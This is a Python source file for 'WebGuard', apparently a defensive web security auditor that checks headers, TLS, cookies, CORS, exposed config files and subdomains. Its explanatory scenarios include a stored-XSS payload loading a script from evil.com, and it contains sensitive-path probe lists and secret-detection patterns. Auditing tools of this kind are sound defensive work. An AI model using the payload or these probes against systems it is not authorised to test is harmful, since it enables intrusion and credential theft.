"""
WebGuard - Defensive Security Audit Tool
Read-only. No attack payloads. Checks your own web infrastructure.

Fixed bugs:
  - Em dash in User-Agent caused UnicodeEncodeError on every request (root cause)
  - Proxy/firewall intercept detection (x-deny-reason header)
  - Status 403/407 from intermediary treated as real site response
  - Missing headers now shown with full context and remediation
  - HSTS, CSP, cookie flags explained in plain language with risk impact
"""

import requests
import ssl
import socket
import hashlib
import re
import urllib.parse
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from collections import Counter
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ── User-Agent: ASCII only — no unicode, no em dashes
UA = {"User-Agent": "WebGuard-SecurityAudit/1.0 (Defensive read-only scanner)"}
TIMEOUT = 10

# ─────────────────────── Security Header Definitions ───────────────────────
# Each entry: header_key -> (display_name, severity, recommended_value, risk_if_missing, attack_scenario)

SECURITY_HEADERS = {
    "strict-transport-security": (
        "Strict-Transport-Security (HSTS)",
        "HIGH",
        "max-age=31536000; includeSubDomains",
        "Without HSTS, browsers may connect over plain HTTP even on HTTPS sites. "
        "An attacker on the same network (coffee shop Wi-Fi, ISP) can intercept login credentials, "
        "session tokens, and form submissions before the HTTPS connection is established.",
        "A user visits http://yoursite.com — without HSTS the browser doesn't auto-upgrade "
        "to HTTPS, so the attacker intercepts the plaintext HTTP request and steals the session cookie."
    ),
    "content-security-policy": (
        "Content-Security-Policy (CSP)",
        "HIGH",
        "default-src 'self'; script-src 'self'; object-src 'none'",
        "Without CSP, the browser places no restrictions on which scripts can run on the page. "
        "If an attacker injects malicious JavaScript (via a comment field, database compromise, or "
        "third-party script), it runs with full access to cookies, localStorage, and form data.",
        "Attacker injects <script src='https://evil.com/steal.js'> via a stored comment. "
        "Without CSP, the browser loads and executes it, stealing all user credentials."
    ),
    "x-frame-options": (
        "X-Frame-Options",
        "MEDIUM",
        "DENY",
        "Without this header, your page can be embedded inside an iframe on an attacker-controlled site. "
        "The attacker overlays invisible buttons over your UI, tricking users into clicking things they "
        "didn't intend to (clickjacking).",
        "Attacker puts your login page in an invisible iframe and overlays a fake 'Win a prize' button "
        "exactly over your login button. User thinks they're clicking prize button but is actually logging in "
        "to the attacker's session."
    ),
    "x-content-type-options": (
        "X-Content-Type-Options",
        "MEDIUM",
        "nosniff",
        "Without 'nosniff', browsers try to guess the content type of responses. "
        "An attacker can upload a file that looks like an image but contains JavaScript, "
        "and some browsers will execute it.",
        "Attacker uploads malicious.jpg that actually contains JavaScript. Browser sniffs "
        "the content, decides it's a script, and executes it in the context of your site."
    ),
    "referrer-policy": (
        "Referrer-Policy",
        "LOW",
        "strict-origin-when-cross-origin",
        "Without Referrer-Policy, when a user clicks a link leaving your site, "
        "the full URL they came from (including any tokens, IDs, or search terms in the URL) "
        "is sent to the destination site in the Referer header.",
        "User is on https://yoursite.com/reset-password?token=abc123 and clicks an external link. "
        "The token is sent to the external site via the Referer header."
    ),
    "permissions-policy": (
        "Permissions-Policy",
        "LOW",
        "camera=(), microphone=(), geolocation=(), payment=()",
        "Without Permissions-Policy, any script running on your page (including third-party ones) "
        "can request access to the camera, microphone, location, and payment APIs.",
        "Malicious third-party analytics script silently requests microphone access. "
        "Without Permissions-Policy, there is no server-level block on this."
    ),
    "x-xss-protection": (
        "X-XSS-Protection",
        "LOW",
        "1; mode=block",
        "Older browsers (IE, older Chrome) have a built-in XSS filter that this header controls. "
        "While modern browsers have dropped it, setting it protects legacy users.",
        "User on Internet Explorer visits a page with a reflected XSS payload in the URL. "
        "Without this header, the browser's built-in filter is not activated."
    ),
    "cross-origin-opener-policy": (
        "Cross-Origin-Opener-Policy (COOP)",
        "MEDIUM",
        "same-origin",
        "Without COOP, cross-origin pages opened via window.open() can access your page's "
        "JavaScript context, potentially reading sensitive data through side-channel attacks (Spectre).",
        "Attacker opens your banking page from their site. Without COOP, the attacker's page "
        "retains a reference to the window object and can probe memory via timing attacks."
    ),
    "cross-origin-resource-policy": (
        "Cross-Origin-Resource-Policy (CORP)",
        "LOW",
        "same-origin",
        "Without CORP, any website can load your resources (images, scripts, API responses) "
        "via <img>, <script>, or fetch(). This can leak sensitive content cross-origin.",
        "Another site embeds your /api/user-avatar?id=123 as an <img>. Without CORP, "
        "this request succeeds and the cross-origin site can infer private data from the response."
    ),
}

# Severity deduction weights for score
SEV_WEIGHTS = {"CRITICAL": 20, "HIGH": 10, "MEDIUM": 5, "LOW": 2, "INFO": 0, "ERROR": 0}
SEV_ORDER   = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "INFO": 4, "ERROR": 5}

# Sensitive files/paths that should not be publicly accessible
SENSITIVE_PATHS = [
    ("/.env",                  "Environment config file - may contain DB passwords, API keys"),
    ("/.env.local",            "Local environment overrides - often contains secrets"),
    ("/.env.production",       "Production environment config - likely contains live credentials"),
    ("/.git/HEAD",             "Git repository - source code, history, and secrets downloadable"),
    ("/.git/config",           "Git config - exposes remote URLs and internal structure"),
    ("/web.config",            "IIS config - may expose DB connection strings"),
    ("/config.php",            "PHP config - may expose database credentials"),
    ("/wp-config.php",         "WordPress config - database credentials"),
    ("/config.yml",            "YAML application config - may contain secrets"),
    ("/config.json",           "JSON application config - may contain API keys"),
    ("/.htpasswd",             "Apache password file - hashed user credentials"),
    ("/.htaccess",             "Apache access control file"),
    ("/phpinfo.php",           "PHP info page - full server configuration disclosed"),
    ("/server-status",         "Apache server status - live request data"),
    ("/actuator/env",          "Spring Boot environment - may contain credentials"),
    ("/actuator/dump",         "Spring Boot thread dump - internal app state"),
    ("/swagger-ui.html",       "Swagger UI - full API documentation publicly exposed"),
    ("/api-docs",              "API documentation endpoint"),
    ("/graphql",               "GraphQL endpoint - may allow schema introspection"),
    ("/.DS_Store",             "macOS metadata - reveals directory structure"),
]

SUBDOMAIN_WORDLIST = [
    "www", "mail", "ftp", "admin", "api", "dev", "staging", "test",
    "vpn", "portal", "blog", "shop", "cdn", "static", "assets",
    "media", "app", "beta", "secure", "login", "dashboard", "m",
    "mobile", "auth", "smtp", "webmail", "remote", "git", "ci",
]

TECH_SIGNATURES = {
    "WordPress":       [r"wp-content", r"wp-includes"],
    "Drupal":          [r"drupal", r"/sites/default/files"],
    "Joomla":          [r"joomla", r"/components/com_"],
    "React":           [r"data-reactroot", r"__REACT_DEVTOOLS"],
    "Angular":         [r"ng-version"],
    "Vue.js":          [r"vue\.js", r"data-v-"],
    "jQuery":          [r"jquery[\.\-][\d\.]+"],
    "Django":          [r"csrfmiddlewaretoken"],
    "Laravel":         [r"laravel_session"],
    "Bootstrap":       [r"bootstrap\.css", r"bootstrap\.js"],
    "Cloudflare":      [r"__cfduid", r"cf-ray", r"cloudflare"],
    "Google Analytics":[r"google-analytics\.com", r"gtag\("],
}


# ─────────────────────── Core helpers ───────────────────────

def make_finding(title, severity, url, detail, remediation="", cwe="", scenario=""):
    return {
        "id":          hashlib.md5(f"{title}|{url}".encode()).hexdigest()[:8].upper(),
        "title":       title,
        "severity":    severity,
        "url":         url,
        "detail":      detail,
        "remediation": remediation,
        "scenario":    scenario,
        "cwe":         cwe,
        "time":        datetime.now().strftime("%H:%M:%S"),
    }


def safe_get(url, extra_headers=None, allow_redirects=True):
    """
    Returns (response, error_string).
    Detects proxy/firewall intercepts and treats them as connection failures.
    User-Agent is ASCII-only to avoid UnicodeEncodeError.
    """
    hdrs = {**UA, **(extra_headers or {})}
    try:
        r = requests.get(url, headers=hdrs, timeout=TIMEOUT,
                         allow_redirects=allow_redirects, verify=False)

        # Detect sandbox/proxy/firewall intercept
        deny = r.headers.get("x-deny-reason", "")
        if deny:
            return None, f"Blocked by network proxy: {deny}"

        # Detect WAF/firewall block masquerading as a real response
        # (very short 403/407 with no content-type = almost certainly an intermediary)
        if r.status_code in (403, 407) and len(r.content) < 300:
            ct = r.headers.get("content-type", "")
            if "text/plain" in ct or ct == "":
                return None, f"Likely firewall/proxy block: HTTP {r.status_code}"

        return r, None
    except UnicodeEncodeError as e:
        return None, f"Encoding error in request (check URL for special characters): {e}"
    except requests.exceptions.SSLError as e:
        return None, f"SSL error: {str(e)[:120]}"
    except requests.exceptions.ConnectionError:
        return None, "Connection failed - check URL, DNS, and network connectivity"
    except requests.exceptions.Timeout:
        return None, f"Timed out after {TIMEOUT}s"
    except Exception as e:
        return None, str(e)[:200]


def _header_cwe(key):
    return {
        "strict-transport-security":    "CWE-319",
        "content-security-policy":      "CWE-693",
        "x-frame-options":              "CWE-1021",
        "x-content-type-options":       "CWE-16",
        "referrer-policy":              "CWE-200",
        "permissions-policy":           "CWE-16",
        "x-xss-protection":             "CWE-79",
        "cross-origin-opener-policy":   "CWE-346",
        "cross-origin-resource-policy": "CWE-346",
    }.get(key, "N/A")


def _check_header_value(key, val):
    """Returns (is_weak, warning_message) for a present but misconfigured header."""
    v = val.lower().strip()
    if key == "strict-transport-security":
        if "max-age=0" in v:
            return True, f"max-age=0 DISABLES HSTS entirely. Change to max-age=31536000."
        m = re.search(r"max-age=(\d+)", v)
        if m and int(m.group(1)) < 15552000:
            days = int(m.group(1)) // 86400
            return True, f"max-age is only {days} days. Minimum recommended is 180 days (15552000 seconds)."
        if "includesubdomains" not in v:
            return True, "Missing 'includeSubDomains'. Subdomains can still be reached over HTTP."
    if key == "x-frame-options":
        if v not in ("deny", "sameorigin"):
            return True, f"Value '{val}' is not valid. Must be DENY or SAMEORIGIN."
    if key == "x-content-type-options":
        if v != "nosniff":
            return True, f"Value must be exactly 'nosniff', got '{val}'."
    if key == "x-xss-protection":
        if v == "0":
            return True, "Value '0' explicitly DISABLES XSS protection. Remove or set to '1; mode=block'."
    return False, ""


# ─────────────────────── Module 1: Security Headers ───────────────────────

def audit_security_headers(url, callback=None):
    findings = []
    r, err = safe_get(url)

    if r is None:
        findings.append(make_finding(
            "Target Unreachable", "ERROR", url,
            f"WebGuard could not connect to the target: {err}",
            remediation="Verify the URL is correct and the server is reachable. "
                        "Try opening it in a browser first.",
        ))
        return findings

    present = {k.lower(): v for k, v in r.headers.items()}
    if callback:
        callback(f"[HEADERS] Connected: HTTP {r.status_code} | Checking {len(SECURITY_HEADERS)} security headers")

    for key, (name, severity, recommended, risk, scenario) in SECURITY_HEADERS.items():
        if key not in present:
            # Header completely missing
            findings.append(make_finding(
                f"Missing {name}",
                severity,
                url,
                risk,
                remediation=f"Add this header to your web server config:\n"
                            f"  {key}: {recommended}",
                cwe=_header_cwe(key),
                scenario=scenario
            ))
        else:
            # Header present but check if value is weak
            val = present[key]
            is_weak, warn = _check_header_value(key, val)
            if is_weak:
                findings.append(make_finding(
                    f"Weak {name} Configuration",
                    "LOW",
                    url,
                    f"Header is present but the value is insecure: '{val}'. {warn}",
                    remediation=f"Change to: {key}: {recommended}",
                    cwe=_header_cwe(key),
                    scenario=scenario
                ))

    # ── Server / version disclosure
    server = present.get("server", "")
    powered = present.get("x-powered-by", "")
    asp_ver = present.get("x-aspnet-version", "")

    if server:
        if re.search(r"\d+\.\d+", server):
            findings.append(make_finding(
                "Server Version Disclosed",
                "LOW", url,
                f"The Server header exposes version information: '{server}'. "
                "Attackers use this to look up CVEs for that specific version.",
                remediation="Apache: set 'ServerTokens Prod' in httpd.conf\n"
                            "Nginx: set 'server_tokens off' in nginx.conf\n"
                            "IIS: use UrlScan or URL Rewrite to remove Server header",
                cwe="CWE-200"
            ))
        else:
            findings.append(make_finding(
                "Server Technology Disclosed",
                "INFO", url,
                f"Server header reveals technology: '{server}'.",
                remediation="Consider suppressing the Server header entirely.",
                cwe="CWE-200"
            ))

    if powered:
        findings.append(make_finding(
            "X-Powered-By Header Disclosed",
            "LOW", url,
            f"X-Powered-By: '{powered}' reveals your backend technology and version.",
            remediation="PHP: set 'expose_php = Off' in php.ini\n"
                        "Express/Node.js: app.disable('x-powered-by')\n"
                        "ASP.NET: add <httpRuntime enableVersionHeader='false' /> to Web.config",
            cwe="CWE-200"
        ))

    if asp_ver:
        findings.append(make_finding(
            "ASP.NET Version Disclosed",
            "LOW", url,
            f"X-AspNet-Version: '{asp_ver}' reveals exact .NET framework version.",
            remediation="Web.config: <httpRuntime enableVersionHeader='false' />",
            cwe="CWE-200"
        ))

    return findings


# ─────────────────────── Module 2: SSL/TLS ───────────────────────

def audit_ssl(url, callback=None):
    findings = []
    parsed = urllib.parse.urlparse(url)

    if parsed.scheme != "https":
        findings.append(make_finding(
            "No HTTPS - Plain HTTP Detected",
            "CRITICAL", url,
            "The site is served over plain HTTP. Every byte — including passwords, "
            "session tokens, and personal data — is transmitted in cleartext and can be "
            "read by anyone on the same network (ISP, router, Wi-Fi).",
            remediation="1. Get a free TLS certificate from Let's Encrypt (certbot)\n"
                        "2. Configure your web server to listen on port 443\n"
                        "3. Redirect all HTTP traffic to HTTPS with a 301 redirect\n"
                        "4. Add HSTS header once HTTPS is working",
            cwe="CWE-319",
            scenario="User logs in at a coffee shop. Attacker running Wireshark on the same "
                     "Wi-Fi sees the POST /login request with username and password in plaintext."
        ))
        return findings

    host = parsed.netloc.split(":")[0]
    if callback:
        callback(f"[SSL] Connecting to {host}:443 for certificate analysis")

    try:
        ctx = ssl.create_default_context()
        with socket.create_connection((host, 443), timeout=TIMEOUT) as sock:
            with ctx.wrap_socket(sock, server_hostname=host) as s:
                cert   = s.getpeercert()
                proto  = s.version()
                cipher = s.cipher()

                if callback:
                    callback(f"[SSL] Protocol: {proto} | Cipher: {cipher[0] if cipher else 'unknown'}")

                # Expiry
                exp_str = cert.get("notAfter", "")
                if exp_str:
                    exp_dt    = datetime.strptime(exp_str, "%b %d %H:%M:%S %Y %Z")
                    days_left = (exp_dt - datetime.utcnow()).days
                    if days_left < 0:
                        findings.append(make_finding(
                            "SSL Certificate Expired",
                            "CRITICAL", url,
                            f"The certificate expired {abs(days_left)} days ago on {exp_str}. "
                            "All browsers show a full-page security error — users cannot connect.",
                            remediation="Renew immediately:\n"
                                        "  certbot renew --force-renewal\n"
                                        "Set up auto-renewal: certbot renew runs via cron or systemd timer.",
                            cwe="CWE-298"
                        ))
                    elif days_left < 14:
                        findings.append(make_finding(
                            "SSL Certificate Expiring in Under 14 Days",
                            "HIGH", url,
                            f"Certificate expires in {days_left} days ({exp_str}). "
                            "Users will start seeing browser warnings imminently.",
                            remediation="Renew now: certbot renew --force-renewal",
                            cwe="CWE-298"
                        ))
                    elif days_left < 30:
                        findings.append(make_finding(
                            "SSL Certificate Expiring Soon",
                            "MEDIUM", url,
                            f"Certificate expires in {days_left} days ({exp_str}).",
                            remediation="Renew within the next week. Enable auto-renewal to prevent this.",
                            cwe="CWE-298"
                        ))
                    else:
                        findings.append(make_finding(
                            "SSL Certificate Valid",
                            "INFO", url,
                            f"Certificate is valid for {days_left} more days (expires {exp_str}). "
                            f"Protocol: {proto} | Cipher: {cipher[0] if cipher else 'N/A'}",
                            remediation=""
                        ))

                # Deprecated protocol
                if proto in ("TLSv1", "TLSv1.1", "SSLv3", "SSLv2"):
                    findings.append(make_finding(
                        f"Deprecated TLS Version: {proto}",
                        "HIGH", url,
                        f"Server negotiated {proto} which has publicly known vulnerabilities: "
                        "BEAST (TLS 1.0), POODLE (SSL 3.0), and CRIME. These can be exploited "
                        "to decrypt traffic.",
                        remediation="Disable old TLS versions:\n"
                                    "  Nginx:  ssl_protocols TLSv1.2 TLSv1.3;\n"
                                    "  Apache: SSLProtocol -all +TLSv1.2 +TLSv1.3\n"
                                    "  IIS:    Disable via Windows Registry or IIS Crypto tool",
                        cwe="CWE-326"
                    ))

                # Weak cipher
                cn = cipher[0].upper() if cipher else ""
                weak = [w for w in ["RC4", "DES", "3DES", "MD5", "NULL", "EXPORT", "ANON"] if w in cn]
                if weak:
                    findings.append(make_finding(
                        "Weak TLS Cipher Suite",
                        "HIGH", url,
                        f"Weak cipher negotiated: {cipher[0]}. "
                        f"These ciphers ({', '.join(weak)}) can be broken with modern hardware.",
                        remediation="Use Mozilla SSL Config Generator at ssl-config.mozilla.org "
                                    "to generate a hardened config for your server type.",
                        cwe="CWE-326"
                    ))

    except ssl.SSLCertVerificationError as e:
        findings.append(make_finding(
            "SSL Certificate Verification Failed",
            "HIGH", url,
            f"Certificate failed verification: {str(e)[:200]}. "
            "This could be self-signed, expired, or issued for a different hostname.",
            remediation="Obtain a certificate from a trusted CA (e.g. Let's Encrypt, DigiCert). "
                        "Self-signed certs are not appropriate for production.",
            cwe="CWE-295"
        ))
    except ConnectionRefusedError:
        findings.append(make_finding(
            "HTTPS Port Not Open",
            "HIGH", url,
            "Port 443 is not accepting connections. The server may not have TLS configured.",
            remediation="Install and configure a TLS certificate and ensure port 443 is open "
                        "in your firewall.",
            cwe="CWE-319"
        ))
    except socket.timeout:
        findings.append(make_finding(
            "SSL Connection Timed Out",
            "ERROR", url,
            "SSL handshake timed out. The server may be slow or port 443 may be filtered.",
            remediation="Check firewall rules and that port 443 is open."
        ))
    except Exception as e:
        findings.append(make_finding(
            "SSL Analysis Error", "ERROR", url,
            f"Could not complete SSL analysis: {str(e)[:200]}"
        ))

    return findings


# ─────────────────────── Module 3: HTTP to HTTPS Redirect ───────────────────────

def check_https_redirect(url, callback=None):
    findings = []
    parsed = urllib.parse.urlparse(url)
    root   = f"{parsed.scheme}://{parsed.netloc}"
    http_url = f"http://{parsed.netloc}/"

    if callback:
        callback(f"[REDIRECT] Checking if HTTP redirects to HTTPS")

    r, err = safe_get(http_url, allow_redirects=False)
    if r is None:
        # HTTP port not listening — actually fine, means HTTP is disabled
        return findings

    if r.status_code in (301, 302, 307, 308):
        loc = r.headers.get("Location", "")
        if loc.startswith("https://"):
            findings.append(make_finding(
                "HTTP to HTTPS Redirect Active",
                "INFO", http_url,
                f"HTTP correctly redirects to HTTPS using HTTP {r.status_code}.",
                remediation=""
            ))
            if r.status_code != 301:
                findings.append(make_finding(
                    "HTTPS Redirect Should Be Permanent (301)",
                    "LOW", http_url,
                    f"The redirect uses HTTP {r.status_code} (temporary). "
                    "Browsers do not cache temporary redirects, so every first HTTP "
                    "request is unprotected until the redirect response arrives.",
                    remediation="Change the redirect to 301 (Moved Permanently) so browsers "
                                "cache it and skip the HTTP step on future visits.",
                    cwe="CWE-319"
                ))
        else:
            findings.append(make_finding(
                "HTTP Does Not Redirect to HTTPS",
                "HIGH", http_url,
                f"The HTTP version of the site does not redirect to HTTPS "
                f"(redirects to: '{loc}'). Users who type the URL without https:// "
                "or click old HTTP bookmarks get an unencrypted connection.",
                remediation="Add a 301 redirect from HTTP to HTTPS:\n"
                            "  Apache:  Redirect permanent / https://yoursite.com/\n"
                            "  Nginx:   return 301 https://$host$request_uri;\n"
                            "  IIS:     Use URL Rewrite module",
                cwe="CWE-319"
            ))
    elif r.status_code == 200:
        findings.append(make_finding(
            "Site Serves Content Over HTTP (No Redirect)",
            "HIGH", http_url,
            "The site responds with a full page over HTTP without redirecting to HTTPS. "
            "Any user accessing the HTTP version has their traffic exposed in plaintext.",
            remediation="Configure a 301 redirect from all HTTP traffic to HTTPS. "
                        "Then add HSTS to prevent browsers from ever trying HTTP again.",
            cwe="CWE-319",
            scenario="User bookmarked http://yoursite.com/account. Every visit sends their "
                     "session cookie over plaintext HTTP."
        ))

    return findings


# ─────────────────────── Module 4: Cookie Security ───────────────────────

def audit_cookies(url, callback=None):
    findings = []
    r, err = safe_get(url)
    if not r:
        return findings

    raw_headers = [v for k, v in r.headers.items() if k.lower() == "set-cookie"]
    if not raw_headers:
        return findings

    if callback:
        callback(f"[COOKIES] Found {len(raw_headers)} cookie(s) — auditing security flags")

    for raw in raw_headers:
        raw_lower = raw.lower()
        name = raw.split("=")[0].strip()

        if "httponly" not in raw_lower:
            findings.append(make_finding(
                "Cookie Missing HttpOnly Flag",
                "MEDIUM", url,
                f"Cookie '{name}' can be read by JavaScript. If an attacker manages to inject "
                "script on this page, they can steal this cookie and hijack the user's session.",
                remediation=f"Add HttpOnly to the cookie:\n  Set-Cookie: {name}=value; HttpOnly; Secure; SameSite=Lax",
                cwe="CWE-1004",
                scenario=f"XSS attack runs document.cookie and sends '{name}' to attacker's server, "
                         "instantly hijacking the user's logged-in session."
            ))

        if "secure" not in raw_lower:
            findings.append(make_finding(
                "Cookie Missing Secure Flag",
                "MEDIUM", url,
                f"Cookie '{name}' will be sent over plain HTTP connections as well as HTTPS. "
                "On a network with a man-in-the-middle, this cookie is exposed.",
                remediation=f"Add Secure flag:\n  Set-Cookie: {name}=value; HttpOnly; Secure; SameSite=Lax",
                cwe="CWE-614",
                scenario=f"User on hotel Wi-Fi accesses http://yoursite.com. The '{name}' cookie "
                         "is transmitted in plaintext and intercepted."
            ))

        if "samesite" not in raw_lower:
            findings.append(make_finding(
                "Cookie Missing SameSite Attribute",
                "LOW", url,
                f"Cookie '{name}' has no SameSite attribute. This means it is sent with "
                "cross-site requests, enabling Cross-Site Request Forgery (CSRF) attacks.",
                remediation=f"Add SameSite=Lax or SameSite=Strict:\n  Set-Cookie: {name}=value; HttpOnly; Secure; SameSite=Lax",
                cwe="CWE-352",
                scenario=f"Attacker hosts a page with a hidden form that submits to your site. "
                         f"Because '{name}' has no SameSite, the browser sends it with the forged request."
            ))

    return findings


# ─────────────────────── Module 5: CORS ───────────────────────

def audit_cors(url, callback=None):
    findings = []
    if callback:
        callback(f"[CORS] Checking CORS policy")

    r, err = safe_get(url, extra_headers={"Origin": "https://audit-check.webguard.example"})
    if not r:
        return findings

    acao = r.headers.get("Access-Control-Allow-Origin", "")
    acac = r.headers.get("Access-Control-Allow-Credentials", "").lower()
    acam = r.headers.get("Access-Control-Allow-Methods", "")

    if not acao:
        findings.append(make_finding(
            "No CORS Policy Set",
            "INFO", url,
            "No Access-Control-Allow-Origin header returned. This is correct if this "
            "endpoint is not intended for cross-origin access.",
            remediation="If cross-origin access is needed by a frontend on a different domain, "
                        "define an explicit origin whitelist."
        ))
        return findings

    if acao == "*" and acac == "true":
        findings.append(make_finding(
            "CORS: Wildcard Origin with Credentials Allowed",
            "HIGH", url,
            "CORS is configured with both wildcard origin (*) and credentials allowed. "
            "Any website can make authenticated requests on behalf of your logged-in users. "
            "Browsers reject this combination but it signals a fundamentally broken CORS policy.",
            remediation="Never combine wildcard ACAO with Allow-Credentials. "
                        "Use an explicit whitelist: Access-Control-Allow-Origin: https://yourdomain.com",
            cwe="CWE-942"
        ))
    elif acao == "*":
        findings.append(make_finding(
            "CORS: Wildcard Origin Allowed",
            "MEDIUM", url,
            "Any website can read responses from this endpoint via fetch() or XMLHttpRequest. "
            "This is acceptable for fully public APIs, but dangerous if the response contains "
            "any user-specific or sensitive data.",
            remediation="If the response contains any private data, restrict the origin:\n"
                        "  Access-Control-Allow-Origin: https://yourfrontend.com",
            cwe="CWE-942"
        ))

    if acam and any(m in acam.upper() for m in ["DELETE", "PUT", "PATCH"]) and acao == "*":
        findings.append(make_finding(
            "CORS: Write Methods Allowed from Any Origin",
            "MEDIUM", url,
            f"Cross-origin write requests ({acam}) are allowed from any origin. "
            "Any website can trigger data modifications on your API.",
            remediation="Restrict write method CORS to your own frontend origin.",
            cwe="CWE-942"
        ))

    return findings


# ─────────────────────── Module 6: Sensitive File Exposure ───────────────────────

def check_sensitive_files(base_url, callback=None):
    findings = []
    parsed = urllib.parse.urlparse(base_url)
    root   = f"{parsed.scheme}://{parsed.netloc}"

    # Soft-404 canary
    canary_r, _ = safe_get(root + "/webguard-canary-check-zz9q8w7e6r5t")
    canary_len  = 0
    canary_body = ""
    if canary_r and canary_r.status_code == 200:
        canary_body = canary_r.text
        canary_len  = len(canary_body)
        if callback:
            callback(f"[FILES] Soft-404 detected (site returns 200 for nonexistent paths)")

    def is_soft_404(r):
        if not canary_len:
            return False
        if r.text == canary_body:
            return True
        return canary_len > 0 and abs(len(r.text) - canary_len) / canary_len < 0.05

    SECRET_PATTERNS = [
        r"(?i)(DB_PASSWORD|DB_PASS|DATABASE_PASSWORD)\s*=\s*\S+",
        r"(?i)(API_KEY|APIKEY|api_key)\s*[=:]\s*\S+",
        r"(?i)(SECRET|APP_SECRET|SECRET_KEY)\s*[=:]\s*\S+",
        r"(?i)(AWS_ACCESS_KEY|aws_access_key_id)\s*=\s*\S+",
        r"(?i)password\s*=\s*.{4,}",
        r"(?i)private.?key",
        r"\[database\]",
        r"ref: refs/heads/",  # .git/HEAD
    ]

    def check_path(path, description):
        url = root + path
        r, err = safe_get(url)
        if not r or r.status_code != 200:
            return None
        if is_soft_404(r):
            return None
        has_secrets = any(re.search(pat, r.text) for pat in SECRET_PATTERNS)
        sev = "CRITICAL" if has_secrets else "HIGH"
        detail = (
            f"'{path}' is publicly accessible and CONTAINS CREDENTIAL/SECRET PATTERNS. "
            "Database passwords, API keys, or private keys may be exposed."
            if has_secrets else
            f"'{path}' is publicly accessible. {description}"
        )
        return make_finding(
            "Sensitive File Publicly Accessible", sev, url, detail,
            remediation=f"Block access immediately in your web server config:\n"
                        f"  Nginx:  location ~ {path} {{ return 403; }}\n"
                        f"  Apache: <Files '{path.lstrip('/')}'> Require all denied </Files>\n"
                        f"If credentials are in this file, rotate them immediately.",
            cwe="CWE-538",
            scenario=f"Attacker requests {url} — downloads your config file and uses "
                     "the credentials to access your database or third-party services."
        )

    if callback:
        callback(f"[FILES] Checking {len(SENSITIVE_PATHS)} sensitive paths")

    with ThreadPoolExecutor(max_workers=8) as ex:
        futures = {ex.submit(check_path, p, d): p for p, d in SENSITIVE_PATHS}
        for f in as_completed(futures):
            res = f.result()
            if res:
                if callback:
                    callback(f"[FILES] EXPOSED: {res['url']}")
                findings.append(res)

    return findings


# ─────────────────────── Module 7: robots.txt & sitemap ───────────────────────

def audit_robots_sitemap(base_url, callback=None):
    findings = []
    parsed = urllib.parse.urlparse(base_url)
    root   = f"{parsed.scheme}://{parsed.netloc}"

    r, _ = safe_get(f"{root}/robots.txt")
    if r and r.status_code == 200 and len(r.text) > 10:
        disallowed = []
        for line in r.text.splitlines():
            s = line.strip()
            if s.lower().startswith("disallow:"):
                path = s.split(":", 1)[1].strip()
                if path and path != "/":
                    disallowed.append(path)

        if callback:
            callback(f"[ROBOTS] {len(disallowed)} Disallow path(s) found in robots.txt")

        if disallowed:
            findings.append(make_finding(
                "robots.txt Discloses Restricted Paths",
                "LOW", f"{root}/robots.txt",
                f"robots.txt lists {len(disallowed)} path(s) marked as restricted: "
                + ", ".join(disallowed[:8]) + (" ..." if len(disallowed) > 8 else "") + ". "
                "robots.txt is public by design, so this tells attackers exactly "
                "which paths to investigate.",
                remediation="robots.txt is NOT a security control. Never rely on it to hide "
                            "sensitive paths. Protect sensitive paths with proper authentication "
                            "and access control instead.",
                cwe="CWE-200"
            ))

    r2, _ = safe_get(f"{root}/sitemap.xml")
    if r2 and r2.status_code == 200 and "<loc>" in r2.text:
        count = len(re.findall(r"<loc>", r2.text))
        if callback:
            callback(f"[SITEMAP] sitemap.xml found with {count} URLs")
        findings.append(make_finding(
            "sitemap.xml Publicly Available",
            "INFO", f"{root}/sitemap.xml",
            f"sitemap.xml lists {count} URLs and is publicly accessible. "
            "Normal for public websites, but provides a complete site map to automated scanners.",
            remediation="Ensure no non-public URLs appear in the sitemap. "
                        "Admin, API, and internal paths should not be listed here."
        ))

    return findings


# ─────────────────────── Module 8: Technology Fingerprinting ───────────────────────

def fingerprint_technologies(url, callback=None):
    detected = set()
    r, _ = safe_get(url)
    if not r:
        return []

    header_str = "\n".join(f"{k}: {v}" for k, v in r.headers.items())
    combined   = r.text + "\n" + header_str
    server     = r.headers.get("Server", "")
    powered    = r.headers.get("X-Powered-By", "")
    combined  += f"\n{server}\n{powered}"

    for tech, patterns in TECH_SIGNATURES.items():
        for pat in patterns:
            if re.search(pat, combined, re.IGNORECASE):
                detected.add(tech)
                break

    if re.search(r"nginx",    server, re.I): detected.add("Nginx")
    if re.search(r"apache",   server, re.I): detected.add("Apache")
    if re.search(r"php",      powered, re.I): detected.add("PHP")
    if re.search(r"express",  powered, re.I): detected.add("Node.js/Express")
    if re.search(r"asp\.net", powered, re.I): detected.add("ASP.NET")
    if "__VIEWSTATE" in r.text: detected.add("ASP.NET WebForms")

    if callback and detected:
        callback(f"[TECH] Detected: {', '.join(sorted(detected))}")

    return sorted(detected)


# ─────────────────────── Module 9: Subdomain Discovery ───────────────────────

def discover_subdomains(base_url, callback=None):
    findings  = []
    found     = []
    parsed    = urllib.parse.urlparse(base_url)
    parts     = parsed.netloc.split(".")
    if len(parts) < 2:
        return findings, found

    domain = ".".join(parts[-2:])

    def resolve(sub):
        host = f"{sub}.{domain}"
        try:
            socket.setdefaulttimeout(3)
            ip = socket.gethostbyname(host)
            return host, ip
        except Exception:
            return None

    with ThreadPoolExecutor(max_workers=20) as ex:
        futures = {ex.submit(resolve, s): s for s in SUBDOMAIN_WORDLIST}
        for f in as_completed(futures):
            res = f.result()
            if res:
                host, ip = res
                if callback:
                    callback(f"[SUBDOMAIN] Active: {host} -> {ip}")
                found.append((host, ip))

    if found:
        findings.append(make_finding(
            "Active Subdomains Discovered",
            "INFO", f"https://{domain}",
            f"DNS resolved {len(found)} active subdomain(s): "
            + ", ".join(f"{h} ({ip})" for h, ip in sorted(found)[:10]),
            remediation="Audit each subdomain to ensure it has the same security controls as "
                        "the main site. Decommission unused subdomains. Ensure dev/staging "
                        "subdomains require authentication and are not publicly accessible.",
            cwe="CWE-200"
        ))

    return findings, sorted([h for h, _ in found])


# ─────────────────────── Module 10: Security Score ───────────────────────

def calculate_score(findings):
    deductions = sum(SEV_WEIGHTS.get(f["severity"], 0) for f in findings)
    score = max(0, 100 - deductions)
    if score >= 90: grade = "A"
    elif score >= 75: grade = "B"
    elif score >= 60: grade = "C"
    elif score >= 40: grade = "D"
    else: grade = "F"
    return score, grade


# ─────────────────────── Master Audit ───────────────────────

